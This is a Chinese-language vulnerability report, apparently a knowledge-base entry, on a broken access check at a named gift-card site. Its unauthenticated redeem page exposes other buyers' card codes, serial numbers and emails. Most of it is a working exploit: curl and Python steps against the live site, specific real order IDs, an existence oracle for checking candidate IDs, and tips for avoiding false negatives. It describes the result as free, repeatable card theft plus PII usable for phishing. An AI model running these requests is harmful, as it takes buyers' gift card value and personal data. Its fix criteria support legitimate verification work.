# RefillArena /en/redeem/{order_id} 零鉴权 SSR 直出他人已交付订单券码

## 一句话
礼品卡站的「兑换/查看券码」页面 `/[lang]/redeem/[orderid]` 只按路径里的 `order_id` 查订单，**完全不校验会话与归属**；只要该单 `payment_status=delivered`，服务端就把 **Card Code（可直接兑换的券码）+ Serial Number + 买家邮箱 + 面额/实付金额** 全部渲染进 HTML。零 Cookie、零 Authorization、零账号即可读取任意已知 `order_id` 的券码，构成绕过 `/api/users/order-details` 归属校验的**页面级取码通道**。

## 前置条件
1. **零账号 / 零 Cookie / 零 Authorization**。
2. 一个**已交付（delivered）**订单的 `order_id`：8 位**大写**十六进制（如 `676CA7E8`）。来源：买家分享链接、历史泄露、邮件/客服记录、前端 chunk、订单列表页 HTML。
3. 直连源站：`curl --noproxy '*'`（本机代理/mitm 会改写响应造成假阴性）。
4. 不需要 UA、Referer、Origin、任何自定义头。

## 复现（curl，零凭据）

```bash
B=https://refillarena.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
ORDER=676CA7E8          # 换成任意已交付单的 8 位大写 hex

# 0) 基线与指纹
curl -sS --noproxy '*' -A "$UA" -D hdr.txt -o page.html \
     -w 'code=%{http_code} size=%{size_download}\n' \
     "$B/en/redeem/$ORDER"
# 期望：code=200 size≈242301，content-type: text/html; charset=utf-8

# 1) 主判据：正文解析订单块与券码字段
python3 - <<'PY'
import re
h = open('page.html', encoding='utf-8', errors='ignore').read()
txt = re.sub(r'<script[\s\S]*?</script>', '', h)
txt = re.sub(r'<[^>]+>', ' | ', txt)
txt = re.sub(r'\s+', ' ', txt); txt = re.sub(r'(\|\s*)+', '| ', txt)
i = txt.find('Order Details')
print(txt[i:i+420] if i >= 0 else 'NO ORDER DETAILS')
print('CODE_TAGS =', re.findall(r'font-mono text-sm">([^<]{4,40})</code>', h))
PY

# 2) 抗缓存：换新连接重复一次，比 md5 与响应头
curl -sS --noproxy '*' -A "$UA" -o page2.html -w 'size=%{size_download}\n' \
     "$B/en/redeem/$ORDER"
md5sum page.html page2.html
grep -iE 'cache-control|x-nextjs|^age:|etag|content-type' hdr.txt

# 3) 阴性对照 A：本任务自建的 pending 单（或任意未交付单）
curl -sS --noproxy '*' -A "$UA" -o pending.html -w 'pending=%{http_code}/%{size_download}\n' \
     "$B/en/redeem/C935FE09"
grep -c 'Card Code' pending.html        # 期望 0
grep -o 'Order Not Found' pending.html  # 期望命中

# 4) 阴性对照 B：不存在的单号（软 404 也是 200，必须看正文）
curl -sS --noproxy '*' -o nf.html -w 'nf=%{http_code}/%{size_download}\n' \
     "$B/en/redeem/00000000"
grep -c 'Card Code' nf.html             # 期望 0

# 5) 订单真实性 + 零鉴权存在性 oracle
curl -sS --noproxy '*' "$B/api/orders/$ORDER" -w '\napi=%{http_code}/%{size_download}\n'
# 期望 200 ≈797B：order_id / order_description / payment_status:"delivered" / payment_amount_usd / payment_gateway / createdAt
# 不存在单：404 / 29B {"message":"order not found"}  → 200/767~797B vs 404/29B 可直接做存在性判定

# 6) 门禁对照：同站其它账号页都要求登录，唯独 redeem 不要
for p in /en/account /en/account/orders /en/dashboard; do
  curl -sS --noproxy '*' -A "$UA" -o /dev/null -w "$p -> %{http_code} %{redirect_url}\n" "$B$p"
done
# 期望全部 307 → /login?callback=...
```

### 实测回显（2026-11-10 复核，券码/邮箱已脱敏）
```
HTTP/2 200
content-type: text/html; charset=utf-8
cache-control: private, no-cache, no-store, max-age=0, must-revalidate
vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Accept-Encoding
via: 1.1 Caddy

Order Details | Completed | Order ID: | 676CA7E8 | Email: | <buyer>@gmail.com | Order Date: | 8/13/2024
| Amount Paid: | $ | 510 | Razer Gold Global USD | Gift Card | 500 USD | × | 1
| Card Code | # | 1 | Card Code: | <14位数字> | Serial Number: | <10位数字>
```
`CODE_TAGS` 同时出现两个 `<code>`：券码（14 位纯数字）与 Serial（10 位纯数字）。

## 判据（必须同时成立）
1. **零凭据 200 + 正文直出券码**：无 Cookie/Authorization 请求 `GET /en/redeem/{已交付 order_id}` → 200、`text/html`、约 242KB，正文同时含 `Order ID` / `Email` / `Amount Paid` / `Card Code` / `Serial Number` 五段，且 `Card Code` 的值是长数字串（本次 14 位）、`Serial Number` 为 10 位数字。
2. **服务端实时注入、非缓存**：换新连接二次请求，体积与 md5 完全一致；响应头 `cache-control: private, no-cache, no-store, max-age=0, must-revalidate`，**无** `x-nextjs-cache` / `age` / `etag`。券码出现在服务端渲染的 `<code>` 元素中，不在 `<script>` 水合数据里。
3. **按订单状态渲染（排除固定假数据）**：同一路由打 pending/不存在单 → 页面渲染 `Order Not Found`，`Card Code` 计数为 0；只有 `delivered` 单出码。
4. **口径对照**：同站 `/en/account`、`/en/account/orders`、`/en/dashboard` 零 Cookie 均 307 → `/login?callback=...`，而 `/en/redeem/{order_id}` 零 Cookie 200 直出 ⇒ 是页面路由漏挂归属校验，不是站点有意公开。
5. **订单真实性**：零 Cookie `GET /api/orders/{order_id}` 返回 `payment_status:"delivered"`、`payment_amount_usd`、`order_description`，证明券码对应真实已付款订单、具备实际兑换价值。
6. **可重复**：不同已交付单（本次另测 ABEBC407 525.3 USD、A3785018 315.18 USD）同样零 Cookie 直出各自 Card Code。

## 常见失败原因 / 假阴性来源
- **order_id 大小写**：该路由**大小写敏感**，同一单号小写（`676ca7e8`）被判 `Order Not Found`（237527B）。务必用 8 位**大写** hex。
- **单号长度/格式**：7 位或 9 位均 `Order Not Found`；不要拿 ObjectId 去套页面路由。
- **拿 pending / cancelled 单测**：只渲染 `Order Not Found`，会误判为"已修复"。需先在 `/api/orders/{id}` 确认 `payment_status=delivered`。
- **只看状态码**：不存在单也返回 **HTTP 200**（软 404，约 237.5KB，正文 `Order Not Found`）。必须 grep 正文的 `Card Code` / `Order Details`。
- **只看 RSC 流**：带 `RSC: 1` 的请求返回 `text/x-component`（约 168KB），复核时**未包含**券码；判据必须用 `text/html` 正文。`?_rsc=xxx` 的普通 HTML 请求仍含券码。
- **漏 locale 前缀**：`/redeem/{id}` → 308 跳 `/en/redeem/{id}`，跟随跳转即可（`-L`）。
- **走代理/边缘改写**：必须 `--noproxy '*'`；代理会改写大小或注入挑战页导致误判。
- **把 242KB 当"页面太大没渲染"**：券码只是其中一小段，需按 `font-mono text-sm">…</code>` 或 `Card Code` 标签定位。

## 影响
- **直接获卡**：Card Code 即面值（本次为 Razer Gold Global 500 USD，订单实付 $510），可在对应品牌侧直接兑换，零成本、零账号、可重复。
- **PII**：同时泄露买家邮箱、订单日期、实付金额、商品与面额，可用于社工/钓鱼/撞库定向。
- **批量面**：`order_id` 空间为 8 位大写 hex（2^32），生成器高熵不可预测，实际利用依赖**已知/分享/泄露**的 order_id；`/api/orders/{order_id}` 的 `200/767~797B` vs `404/29B {"message":"order not found"}` 提供零鉴权存在性 oracle，可低成本验证候选单号。
- **同类页面变体**：任何 `/[lang]/redeem/[orderid]`、`/order/{id}`、`/gift/{id}` 之类"给买家看的取码页"都可能复制同一缺陷——只要页面自己查库渲染券码而不校验会话归属。

## 修复要点（验证时用于判断是否已修）
- 页面路由必须与 `/api/users/order-details` 同等的归属校验（要求登录 + 校验订单 `client_email` == 会话用户），或改用**不可猜测的 redeem token**（与 `order_id` 分离、一次性/带签名/带过期）。
- 修复后的判据：零 Cookie 访问已交付单 → 307 `/login` 或 404，且正文不含 `Card Code`/`Serial Number`。

## 关联条目
- kb#848：同站 `GET /api/orders/{order_id}` 按登录态分档投影（匿名脱敏 / 登录读他人完整投影），该条**明确没有卡码**；本条是其未覆盖的**页面级发码通道**，危害从 PII 升级为可直接获卡。
- kb#947 / kb#959：零鉴权建单与「请求体 email 当订单归属键」。
- kb#996 / kb#933 / kb#835：账号侧门槛（免 OTP、App 免验证造号、伪造 recaptcha）。